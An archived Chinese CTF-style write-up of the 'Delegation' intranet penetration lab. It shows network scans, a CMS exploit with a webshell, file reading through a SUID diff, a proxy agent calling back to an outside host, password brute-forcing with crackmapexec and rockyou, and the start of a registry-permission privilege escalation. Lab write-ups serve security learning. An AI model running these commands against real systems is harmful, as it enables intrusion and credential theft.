---
title: 春秋云境 Delegation
author: sunempty
blog_name: sunempty
blog_url: https://sun1028.top/
source_url: https://sun1028.top/2025/12/14/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83-delegation
published_at: '2025-12-14'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Web
- Java
- CTF
- 学习笔记
- sunempty
- 云境
- 内网渗透
summary: fscan扫一下 F:\渗透工具\fscan\1.8.2>fscan64.exe -h 39.99.14 […]
license: 版权归原作者所有
content_hash: sha256:9632d534cb9d4b05cc17b04a9b753671f21728f41a93b146cb115daae1d5ff40
---

> **原文标题**：春秋云境 Delegation
> **作者 / 博客**：sunempty（[sunempty](https://sun1028.top/)）
> **原文链接**：<https://sun1028.top/2025/12/14/%E6%98%A5%E7%A7%8B%E4%BA%91%E5%A2%83-delegation>
> **发布日期**：2025-12-14 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

fscan扫一下

```
F:\渗透工具\fscan\1.8.2>fscan64.exe -h 39.99.141.53
​
   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.2
start infoscan
(icmp) Target 39.99.141.53    is alive
[*] Icmp alive hosts len is: 1
39.99.141.53:3306 open
39.99.141.53:80 open
39.99.141.53:22 open
39.99.141.53:21 open
[*] alive ports len is: 4
start vulscan
[*] WebTitle: http://39.99.141.53       code:200 len:68104  title:中文网页标题
已完成 3/4 [-] ftp://39.99.141.53:21 ftp ftp1 530 Login incorrect.
已完成 3/4 [-] ftp://39.99.141.53:21 ftp 666666 530 Login incorrect.
```

访问网站，CMS框架，查看源代码看到版本信息

![](./images/01.webp)

Google一下第一个就是，CVE-2021-42643

照着打就可以，传小马

![](./images/02.webp)

蚁剑连接一下

```
(www-data:/var/www/html) $ whoami
www-data
(www-data:/var/www/html) $ sudo -l
sudo: a terminal is required to read the password; either use the -S option to read from standard input or configure an askpass helper
(www-data:/var/www/html) $ find / -perm -u=s -type f 2>/dev/null
(www-data:/var/www/html) $ find / -perm -u=s -type f 2>/dev/null
/usr/bin/stapbpf
/usr/bin/gpasswd
/usr/bin/chfn
/usr/bin/su
/usr/bin/chsh
/usr/bin/staprun
/usr/bin/at
/usr/bin/diff
/usr/bin/fusermount
/usr/bin/sudo
/usr/bin/mount
/usr/bin/newgrp
/usr/bin/umount
/usr/bin/passwd
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/eject/dmcrypt-get-device
```

一眼diff提权，我们找一下flag的位置

```
(www-data:/var/www/html) $ find / -name 'flag'
find: '/usr/local/aegis/globalcfg/quarantine': Permission denied
find: '/usr/local/aegis/globalcfg/aegisdb': Permission denied
find: '/usr/local/aegis/globalcfg/quara_hex': Permission denied
find: '/usr/local/aegis/globalcfg/vulfilebackup': Permission denied
find: '/usr/local/aegis/globalcfg/cache': Permission denied
find: '/lost+found': Permission denied
/home/flag
find: '/root': Permission denied
find: '/run/chrony': Permission denied
find: '/run/sudo': Permission denied
·····
```

```
(www-data:/var/www/html) $ diff --line-format=%L /dev/null "/home/flag/flag01.txt"
  ____  U _____ u  _     U _____ u   ____      _       _____             U  ___ u  _   _
 |  _"\ \| ___"|/ |"|    \| ___"|/U /"___|uU  /"\  u  |_ " _|     ___     \/"_ \/ | \ |"|
/| | | | |  _|" U | | u   |  _|"  \| |  _ / \/ _ \/     | |      |_"_|    | | | |<|  \| |>
U| |_| |\| |___  \| |/__  | |___   | |_| |  / ___ \    /| |\      | | .-,_| |_| |U| |\  |u
 |____/ u|_____|  |_____| |_____|   \____| /_/   \_\  u |_|U    U/| |\u\_)-\___/  |_| \_|
  |||_   <<   >>  //  \\  <<   >>   _)(|_   \\    >>  _// \\_.-,_|___|_,-.  \\    ||   \\,-.
 (__)_) (__) (__)(_")("_)(__) (__) (__)__) (__)  (__)(__) (__)\_)-' '-(_/  (__)   (_")  (_/
flag01: flag{73d14841-d32f-43f2-ae0f-e1594baefe0b}
Great job!!!!!!
Here is the hint: WIN19\Adrian
I'll do whatever I can to rock you...
```

题目还给了hint-`WIN19\Adrian`

接下来是内网环节，上传fscan和sotoaway

```
chmod +x *
​
./fscan -h 172.22.4.36/24
```

result.txt内容

```
[2025-12-14 14:14:02] [HOST] 目标:172.22.4.7 状态:alive 详情:protocol=ICMP
[2025-12-14 14:14:03] [HOST] 目标:172.22.4.19 状态:alive 详情:protocol=ICMP
[2025-12-14 14:14:03] [HOST] 目标:172.22.4.36 状态:alive 详情:protocol=ICMP
[2025-12-14 14:14:03] [HOST] 目标:172.22.4.45 状态:alive 详情:protocol=ICMP
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.36 状态:open 详情:port=22
[2025-12-14 14:14:09] [SERVICE] 目标:172.22.4.36 状态:identified 详情:os=Linux, info=Ubuntu Linux; protocol 2.0, banner=SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.5., port=22, service=ssh, version=8.2p1 Ubuntu 4ubuntu0.5, product=OpenSSH
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.45 状态:open 详情:port=80
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.36 状态:open 详情:port=80
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.7 状态:open 详情:port=88
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.36 状态:open 详情:port=21
[2025-12-14 14:14:09] [SERVICE] 目标:172.22.4.36 状态:identified 详情:os=Unix, banner=220 (vsFTPd 3.0.3)., port=21, service=ftp, version=3.0.3, product=vsftpd
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.45 状态:open 详情:port=445
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.7 状态:open 详情:port=445
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.19 状态:open 详情:port=445
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.7 状态:open 详情:port=389
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.45 状态:open 详情:port=139
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.45 状态:open 详情:port=135
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.7 状态:open 详情:port=139
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.19 状态:open 详情:port=139
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.19 状态:open 详情:port=135
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.7 状态:open 详情:port=135
[2025-12-14 14:14:09] [PORT] 目标:172.22.4.36 状态:open 详情:port=3306
[2025-12-14 14:14:09] [SERVICE] 目标:172.22.4.36 状态:identified 详情:port=3306, service=mysql, version=8.0.29-0ubuntu0.20.04.3, product=MySQL, banner=[.8.0.29-0ubuntu0.20.04.3.u 4 >)=.N\Pyc1' V_z` caching_sha2_password
[2025-12-14 14:14:14] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=445, service=unknown
[2025-12-14 14:14:14] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=88, service=unknown
[2025-12-14 14:14:14] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=445, service=unknown
[2025-12-14 14:14:14] [SERVICE] 目标:172.22.4.19 状态:identified 详情:port=445, service=unknown
[2025-12-14 14:14:14] [SERVICE] 目标:172.22.4.7 状态:identified 详情:os=Windows, info=Domain: xiaorang.lab, Site: Default-First-Site-Name, port=389, service=ldap, product=Microsoft Windows Active Directory LDAP
[2025-12-14 14:14:14] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=80, service=http
[2025-12-14 14:14:14] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=139, service=unknown, banner=.
[2025-12-14 14:14:14] [SERVICE] 目标:172.22.4.7 状态:identified 详情:service=unknown, banner=., port=139
[2025-12-14 14:14:14] [SERVICE] 目标:172.22.4.19 状态:identified 详情:banner=., port=139, service=unknown
[2025-12-14 14:14:16] [HOST] 目标:172.22.4.7 状态:alive 详情:protocol=ICMP
[2025-12-14 14:14:16] [HOST] 目标:172.22.4.36 状态:alive 详情:protocol=ICMP
[2025-12-14 14:14:16] [HOST] 目标:172.22.4.45 状态:alive 详情:protocol=ICMP
[2025-12-14 14:14:16] [HOST] 目标:172.22.4.19 状态:alive 详情:protocol=ICMP
[2025-12-14 14:14:19] [SERVICE] 目标:172.22.4.36 状态:identified 详情:port=80, service=http
[2025-12-14 14:14:22] [PORT] 目标:172.22.4.36 状态:open 详情:port=22
[2025-12-14 14:14:22] [SERVICE] 目标:172.22.4.36 状态:identified 详情:banner=SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.5., port=22, service=ssh, version=8.2p1 Ubuntu 4ubuntu0.5, product=OpenSSH, os=Linux, info=Ubuntu Linux; protocol 2.0
[2025-12-14 14:14:22] [PORT] 目标:172.22.4.36 状态:open 详情:port=21
[2025-12-14 14:14:22] [SERVICE] 目标:172.22.4.36 状态:identified 详情:port=21, service=ftp, version=3.0.3, product=vsftpd, os=Unix, banner=220 (vsFTPd 3.0.3).
[2025-12-14 14:14:22] [PORT] 目标:172.22.4.7 状态:open 详情:port=88
[2025-12-14 14:14:22] [PORT] 目标:172.22.4.45 状态:open 详情:port=80
[2025-12-14 14:14:22] [PORT] 目标:172.22.4.36 状态:open 详情:port=80
[2025-12-14 14:14:22] [PORT] 目标:172.22.4.45 状态:open 详情:port=445
[2025-12-14 14:14:22] [PORT] 目标:172.22.4.19 状态:open 详情:port=445
[2025-12-14 14:14:22] [PORT] 目标:172.22.4.7 状态:open 详情:port=445
[2025-12-14 14:14:22] [PORT] 目标:172.22.4.7 状态:open 详情:port=389
[2025-12-14 14:14:23] [PORT] 目标:172.22.4.19 状态:open 详情:port=139
[2025-12-14 14:14:23] [PORT] 目标:172.22.4.45 状态:open 详情:port=139
[2025-12-14 14:14:23] [PORT] 目标:172.22.4.19 状态:open 详情:port=135
[2025-12-14 14:14:23] [PORT] 目标:172.22.4.7 状态:open 详情:port=139
[2025-12-14 14:14:23] [PORT] 目标:172.22.4.45 状态:open 详情:port=135
[2025-12-14 14:14:23] [PORT] 目标:172.22.4.7 状态:open 详情:port=135
[2025-12-14 14:14:23] [PORT] 目标:172.22.4.36 状态:open 详情:port=3306
[2025-12-14 14:14:23] [SERVICE] 目标:172.22.4.36 状态:identified 详情:port=3306, service=mysql, version=8.0.29-0ubuntu0.20.04.3, product=MySQL, banner=[.8.0.29-0ubuntu0.20.04.3.6 |WJ=c.<.l.8.?.caching_sha2_password
[2025-12-14 14:14:27] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=88, service=unknown
[2025-12-14 14:14:27] [SERVICE] 目标:172.22.4.45 状态:identified 详情:service=http, port=80
[2025-12-14 14:14:27] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=445, service=unknown
[2025-12-14 14:14:27] [SERVICE] 目标:172.22.4.19 状态:identified 详情:port=445, service=unknown
[2025-12-14 14:14:27] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=445, service=unknown
[2025-12-14 14:14:27] [SERVICE] 目标:172.22.4.7 状态:identified 详情:product=Microsoft Windows Active Directory LDAP, os=Windows, info=Domain: xiaorang.lab, Site: Default-First-Site-Name, port=389, service=ldap
[2025-12-14 14:14:28] [SERVICE] 目标:172.22.4.19 状态:identified 详情:port=139, service=unknown, banner=.
[2025-12-14 14:14:28] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=139, service=unknown, banner=.
[2025-12-14 14:14:28] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=139, service=unknown, banner=.
[2025-12-14 14:14:31] [SERVICE] 目标:172.22.4.36 状态:identified 详情:service=http, port=80
[2025-12-14 14:14:36] [HOST] 目标:172.22.4.7 状态:alive 详情:protocol=ICMP
[2025-12-14 14:14:36] [HOST] 目标:172.22.4.19 状态:alive 详情:protocol=ICMP
[2025-12-14 14:14:36] [HOST] 目标:172.22.4.45 状态:alive 详情:protocol=ICMP
[2025-12-14 14:14:36] [HOST] 目标:172.22.4.36 状态:alive 详情:protocol=ICMP
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.36 状态:open 详情:port=22
[2025-12-14 14:14:42] [SERVICE] 目标:172.22.4.36 状态:identified 详情:os=Linux, info=Ubuntu Linux; protocol 2.0, banner=SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.5., port=22, service=ssh, version=8.2p1 Ubuntu 4ubuntu0.5, product=OpenSSH
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.45 状态:open 详情:port=80
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.36 状态:open 详情:port=80
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.36 状态:open 详情:port=21
[2025-12-14 14:14:42] [SERVICE] 目标:172.22.4.36 状态:identified 详情:port=21, service=ftp, version=3.0.3, product=vsftpd, os=Unix, banner=220 (vsFTPd 3.0.3).
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.7 状态:open 详情:port=88
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.45 状态:open 详情:port=445
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.19 状态:open 详情:port=445
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.7 状态:open 详情:port=445
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.7 状态:open 详情:port=135
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.19 状态:open 详情:port=135
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.7 状态:open 详情:port=389
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.45 状态:open 详情:port=139
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.7 状态:open 详情:port=139
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.45 状态:open 详情:port=135
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.19 状态:open 详情:port=139
[2025-12-14 14:14:42] [PORT] 目标:172.22.4.36 状态:open 详情:port=3306
[2025-12-14 14:14:42] [SERVICE] 目标:172.22.4.36 状态:identified 详情:port=3306, service=mysql, version=8.0.29-0ubuntu0.20.04.3, product=MySQL, banner=[.8.0.29-0ubuntu0.20.04.3.={.k #M.I\A F Wm=qb' caching_sha2_password
[2025-12-14 14:14:47] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=80, service=http
[2025-12-14 14:14:47] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=88, service=unknown
[2025-12-14 14:14:47] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=445, service=unknown
[2025-12-14 14:14:47] [SERVICE] 目标:172.22.4.19 状态:identified 详情:service=unknown, port=445
[2025-12-14 14:14:47] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=445, service=unknown
[2025-12-14 14:14:47] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=389, service=ldap, product=Microsoft Windows Active Directory LDAP, os=Windows, info=Domain: xiaorang.lab, Site: Default-First-Site-Name
[2025-12-14 14:14:47] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=139, service=unknown, banner=.
[2025-12-14 14:14:47] [SERVICE] 目标:172.22.4.7 状态:identified 详情:banner=., port=139, service=unknown
[2025-12-14 14:14:47] [SERVICE] 目标:172.22.4.19 状态:identified 详情:banner=., port=139, service=unknown
[2025-12-14 14:14:51] [SERVICE] 目标:172.22.4.36 状态:identified 详情:port=80, service=http
[2025-12-14 14:15:14] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=135, service=unknown
[2025-12-14 14:15:14] [SERVICE] 目标:172.22.4.19 状态:identified 详情:port=135, service=unknown
[2025-12-14 14:15:14] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=135, service=unknown
[2025-12-14 14:15:15] [SERVICE] 目标:172.22.4.7 状态:identified 详情:hostname=DC01, ipv4=[172.22.4.7], ipv6=[]
[2025-12-14 14:15:15] [SERVICE] 目标:172.22.4.45 状态:identified 详情:fingerprints=[], port=80, service=http, title=IIS Windows Server, url=http://172.22.4.45, status_code=200, length=703, server_info=map[accept-ranges:bytes content-length:703 content-type:text/html date:Sun, 14 Dec 2025 06:15:14 GMT etag:"10257bd95886d81:0" last-modified:Wed, 22 Jun 2022 16:55:17 GMT length:703 server:Microsoft-IIS/10.0 status_code:200 title:IIS Windows Server]
[2025-12-14 14:15:15] [SERVICE] 目标:172.22.4.45 状态:identified 详情:ipv6=[], hostname=WIN19, ipv4=[172.22.4.45]
[2025-12-14 14:15:15] [SERVICE] 目标:172.22.4.19 状态:identified 详情:hostname=FILESERVER, ipv4=[172.22.4.19], ipv6=[]
[2025-12-14 14:15:15] [SERVICE] 目标:172.22.4.36 状态:identified 详情:fingerprints=[], port=80, service=http, title=中文网页标题, url=http://172.22.4.36, status_code=200, length=68100, server_info=map[cache-control:no-store, no-cache, must-revalidate content-type:text/html; charset=utf-8 date:Sun, 14 Dec 2025 06:15:15 GMT expires:Thu, 19 Nov 1981 08:52:00 GMT length:68100 pragma:no-cache server:Apache/2.4.41 (Ubuntu) set-cookie:PHPSESSID=e4nqck3fl6md8qc2927drhjij1; path=/ status_code:200 title:中文网页标题 vary:Accept-Encoding]
[2025-12-14 14:15:15] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=445, service=smb, os=Windows Server 2016 Datacenter 14393
[2025-12-14 14:15:15] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=139, domain_name=XIAORANG, workstation_service=WIN19, server_service=WIN19
[2025-12-14 14:15:15] [SERVICE] 目标:172.22.4.7 状态:identified 详情:computer_name=DC01.xiaorang.lab, server_service=DC01, domain_controllers=XIAORANG, port=139, netbios_domain=XIAORANG, netbios_computer=DC01, workstation_service=DC01, os_version=Windows Server 2016 Datacenter 14393, domain_name=xiaorang.lab
[2025-12-14 14:15:15] [SERVICE] 目标:172.22.4.19 状态:identified 详情:netbios_computer=FILESERVER, workstation_service=FILESERVER, server_service=FILESERVER, os_version=Windows Server 2016 Standard 14393, port=139, computer_name=FILESERVER.xiaorang.lab, domain_name=xiaorang.lab, netbios_domain=XIAORANG
[2025-12-14 14:15:28] [SERVICE] 目标:172.22.4.19 状态:identified 详情:port=135, service=unknown
[2025-12-14 14:15:28] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=135, service=unknown
[2025-12-14 14:15:28] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=135, service=unknown
[2025-12-14 14:15:28] [SERVICE] 目标:172.22.4.7 状态:identified 详情:hostname=DC01, ipv4=[172.22.4.7], ipv6=[]
[2025-12-14 14:15:28] [SERVICE] 目标:172.22.4.45 状态:identified 详情:ipv4=[172.22.4.45], ipv6=[], hostname=WIN19
[2025-12-14 14:15:28] [SERVICE] 目标:172.22.4.19 状态:identified 详情:hostname=FILESERVER, ipv4=[172.22.4.19], ipv6=[]
[2025-12-14 14:15:28] [SERVICE] 目标:172.22.4.45 状态:identified 详情:title=IIS Windows Server, url=http://172.22.4.45, status_code=200, length=703, server_info=map[accept-ranges:bytes content-length:703 content-type:text/html date:Sun, 14 Dec 2025 06:15:28 GMT etag:"10257bd95886d81:0" last-modified:Wed, 22 Jun 2022 16:55:17 GMT length:703 server:Microsoft-IIS/10.0 status_code:200 title:IIS Windows Server], fingerprints=[], port=80, service=http
[2025-12-14 14:15:28] [SERVICE] 目标:172.22.4.36 状态:identified 详情:status_code=200, length=68100, server_info=map[cache-control:no-store, no-cache, must-revalidate content-type:text/html; charset=utf-8 date:Sun, 14 Dec 2025 06:15:28 GMT expires:Thu, 19 Nov 1981 08:52:00 GMT length:68100 pragma:no-cache server:Apache/2.4.41 (Ubuntu) set-cookie:PHPSESSID=eb0urisf4kpqhapmgb7t91lj3l; path=/ status_code:200 title:中文网页标题 vary:Accept-Encoding], fingerprints=[], port=80, service=http, title=中文网页标题, url=http://172.22.4.36
[2025-12-14 14:15:28] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=139, domain_name=XIAORANG, workstation_service=WIN19, server_service=WIN19
[2025-12-14 14:15:28] [SERVICE] 目标:172.22.4.19 状态:identified 详情:computer_name=FILESERVER.xiaorang.lab, domain_name=xiaorang.lab, netbios_domain=XIAORANG, netbios_computer=FILESERVER, workstation_service=FILESERVER, server_service=FILESERVER, os_version=Windows Server 2016 Standard 14393, port=139
[2025-12-14 14:15:28] [SERVICE] 目标:172.22.4.7 状态:identified 详情:os=Windows Server 2016 Datacenter 14393, port=445, service=smb
[2025-12-14 14:15:28] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=139, computer_name=DC01.xiaorang.lab, netbios_computer=DC01, workstation_service=DC01, domain_controllers=XIAORANG, os_version=Windows Server 2016 Datacenter 14393, domain_name=xiaorang.lab, netbios_domain=XIAORANG, server_service=DC01
[2025-12-14 14:15:47] [SERVICE] 目标:172.22.4.7 状态:identified 详情:service=unknown, port=135
[2025-12-14 14:15:47] [SERVICE] 目标:172.22.4.19 状态:identified 详情:port=135, service=unknown
[2025-12-14 14:15:47] [SERVICE] 目标:172.22.4.45 状态:identified 详情:service=unknown, port=135
[2025-12-14 14:15:48] [SERVICE] 目标:172.22.4.45 状态:identified 详情:status_code=200, length=703, server_info=map[accept-ranges:bytes content-length:703 content-type:text/html date:Sun, 14 Dec 2025 06:15:48 GMT etag:"10257bd95886d81:0" last-modified:Wed, 22 Jun 2022 16:55:17 GMT length:703 server:Microsoft-IIS/10.0 status_code:200 title:IIS Windows Server], fingerprints=[], port=80, service=http, title=IIS Windows Server, url=http://172.22.4.45
[2025-12-14 14:15:48] [SERVICE] 目标:172.22.4.45 状态:identified 详情:hostname=WIN19, ipv4=[172.22.4.45], ipv6=[]
[2025-12-14 14:15:48] [SERVICE] 目标:172.22.4.19 状态:identified 详情:hostname=FILESERVER, ipv4=[172.22.4.19], ipv6=[]
[2025-12-14 14:15:48] [SERVICE] 目标:172.22.4.7 状态:identified 详情:hostname=DC01, ipv4=[172.22.4.7], ipv6=[]
[2025-12-14 14:15:48] [SERVICE] 目标:172.22.4.36 状态:identified 详情:fingerprints=[], port=80, service=http, title=中文网页标题, url=http://172.22.4.36, status_code=200, length=68100, server_info=map[cache-control:no-store, no-cache, must-revalidate content-type:text/html; charset=utf-8 date:Sun, 14 Dec 2025 06:15:48 GMT expires:Thu, 19 Nov 1981 08:52:00 GMT length:68100 pragma:no-cache server:Apache/2.4.41 (Ubuntu) set-cookie:PHPSESSID=grdqmi49k65la4h5m8en423spl; path=/ status_code:200 title:中文网页标题 vary:Accept-Encoding]
[2025-12-14 14:15:48] [SERVICE] 目标:172.22.4.7 状态:identified 详情:port=445, service=smb, os=Windows Server 2016 Datacenter 14393
[2025-12-14 14:15:48] [SERVICE] 目标:172.22.4.45 状态:identified 详情:server_service=WIN19, port=139, domain_name=XIAORANG, workstation_service=WIN19
[2025-12-14 14:15:48] [SERVICE] 目标:172.22.4.7 状态:identified 详情:computer_name=DC01.xiaorang.lab, netbios_domain=XIAORANG, netbios_computer=DC01, domain_controllers=XIAORANG, port=139, domain_name=xiaorang.lab, workstation_service=DC01, server_service=DC01, os_version=Windows Server 2016 Datacenter 14393
[2025-12-14 14:15:48] [SERVICE] 目标:172.22.4.19 状态:identified 详情:computer_name=FILESERVER.xiaorang.lab, domain_name=xiaorang.lab, netbios_domain=XIAORANG, netbios_computer=FILESERVER, workstation_service=FILESERVER, server_service=FILESERVER, os_version=Windows Server 2016 Standard 14393, port=139
```

- 172.22.4.36 已经拿下
- 172.22.4.45 XIAORANG\WIN19 一个web服务器IIS Windows Server
- 172.22.4.19 FILESERVER.xiaorang.lab
- 172.22.4.7 DC:DC01.xiaorang.lab

```
​
​./linux_x64_admin -l 2334 -s 123
​
./linux_x64_agent -c 39.1xx.xxx.xxx:2334 -s 123 --reconnect 8
```

访问一下内网资源

![](./images/03.webp)

IIS Windows Server，web服务扫一下端口

```
./fscan -h 172.22.4.45  -p 1-65535
```

```
[2025-12-14 14:34:33] [PORT] 目标:172.22.4.45 状态:open 详情:port=80
[2025-12-14 14:34:33] [PORT] 目标:172.22.4.45 状态:open 详情:port=139
[2025-12-14 14:34:33] [PORT] 目标:172.22.4.45 状态:open 详情:port=135
[2025-12-14 14:34:36] [PORT] 目标:172.22.4.45 状态:open 详情:port=445
[2025-12-14 14:34:37] [PORT] 目标:172.22.4.45 状态:open 详情:port=515
[2025-12-14 14:34:38] [SERVICE] 目标:172.22.4.45 状态:identified 详情:banner=., port=139, service=unknown
[2025-12-14 14:34:38] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=80, service=http
[2025-12-14 14:34:41] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=445, service=unknown
[2025-12-14 14:34:42] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=515, service=unknown
[2025-12-14 14:34:48] [PORT] 目标:172.22.4.45 状态:open 详情:port=3389
[2025-12-14 14:34:53] [SERVICE] 目标:172.22.4.45 状态:identified 详情:port=3389, service=unknown
[2025-12-14 14:35:09] [PORT] 目标:172.22.4.45 状态:open 详情:port=15774
```

3389开放，根据提示爆破密码，用rockyou.txt

```
┌──(root㉿kali)-[~]
└─# proxychains4 crackmapexec smb 172.22.4.45 -u Adrian -p rockyou.txt -d WIN19
​
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.4.45:445  ...  OK
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.4.45:445  ...  OK
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.4.45:135  ...  OK
SMB         172.22.4.45     445    WIN19            [*] Windows 10 / Server 2019 Build 17763 x64 (name:WIN19) (domain:WIN19) (signing:False) (SMBv1:False)
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.4.45:445  ...  OK
[proxychains] Strict chain  ...  39.107.115.191:5555  ...  172.22.4.45:445  ...  OK
SMB         172.22.4.45     445    WIN19            [-] WIN19\Adrian:babygirl1 STATUS_PASSWORD_EXPIRED
```

但是是一个过期密码

```
WIN19\Adrian:babygirl1
https://forum.butian.net/share/865远程连接修改密码
```

```
proxychains rdesktop 172.22.4.45
```

登陆`WIN19\Adrian:babygirl1`，按照流程修改密码就可以

![](./images/04.webp)

登上去之后，有其他两个用户，但是权限不高看不了

桌面文件夹的html文件中找到

![](./images/05.webp)

```
Services Registry Permissions Parse the registry and check whether the current user can modify the configuration of any registered service. False High
​
Name              : gupdate
ImagePath         : "C:\Program Files (x86)\Google\Update\GoogleUpdate.exe" /svc
User              : LocalSystem
ModifiablePath    : HKLM\SYSTEM\CurrentControlSet\Services\gupdate
IdentityReference : BUILTIN\Users
Permissions       : WriteDAC, Notify, ReadControl, CreateLink, EnumerateSubKeys, WriteOwner, Delete, CreateSubKey, SetV
                    alue, QueryValue
Status            : Stopped
UserCanStart      : True
UserCanStop       : True
```

Windows 服务权限漏洞（注册表提权）

可以把我们从普通用户权限提升至SYSTEM权限，检查 Windows 注册表键值的访问控制列表（ACL）

```
PS C:\Users\Adrian> Get-Acl -path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" | fl *
>>
​
​
PSPath                  : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentV
                          ersion\Image File Execution Options
PSParentPath            : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentV
                          ersion
PSChildName             : Image File Execution Options
PSDrive                 : HKLM
PSProvider              : Microsoft.PowerShell.Core\Registry
CentralAccessPolicyId   :
CentralAccessPolicyName :
Path                    : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentV
                          ersion\Image File Execution Options
Owner                   : NT AUTHORITY\SYSTEM
Group                   : NT AUTHORITY\SYSTEM
Access                  : {System.Security.AccessControl.RegistryAccessRule, System.Security.AccessControl.RegistryAcce
                          ssRule, System.Security.AccessControl.RegistryAccessRule, System.Security.AccessControl.Regis
                          tryAccessRule...}
Sddl                    : O:SYG:SYD:PAI(A;CIIO;GA;;;CO)(A;;KA;;;SY)(A;CIIO;GA;;;SY)(A;;KA;;;SY)(A;CIIO;GA;;;BA)(A;;KA;;
                          ;BA)(A;CIIO;GR;;;BU)(A;;KR;;;BU)(A;;KR;;;AC)(A;CIIO;GR;;;AC)(A;;KR;;;S-1-15-3-1024-1065365936
                          -1281604716-3511738428-1654721687-432734479-3232135806-4053264122-3456934681)(A;CIIO;GR;;;S-1
                          -15-3-1024-1065365936-1281604716-3511738428-1654721687-432734479-3232135806-4053264122-345693
                          4681)
AccessToString          : CREATOR OWNER Allow  268435456
                          NT AUTHORITY\SYSTEM Allow  FullControl
                          NT AUTHORITY\SYSTEM Allow  268435456
                          NT AUTHORITY\SYSTEM Allow  FullControl
                          BUILTIN\Administrators Allow  268435456
                          BUILTIN\Administrators Allow  FullControl
                          BUILTIN\Users Allow  -2147483648
                          BUILTIN\Users Allow  ReadKey
                          APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES Allow  ReadKey
                          APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES Allow  -2147483648
                          S-1-15-3-1024-1065365936-1281604716-3511738428-1654721687-432734479-3232135806-4053264122-345
                          6934681 Allow  ReadKey
                          S-1-15-3-1024-1065365936-1281604716-3511738428-1654721687-432734479-3232135806-4053264122-345
                          6934681 Allow  -2147483648
AuditToString           :
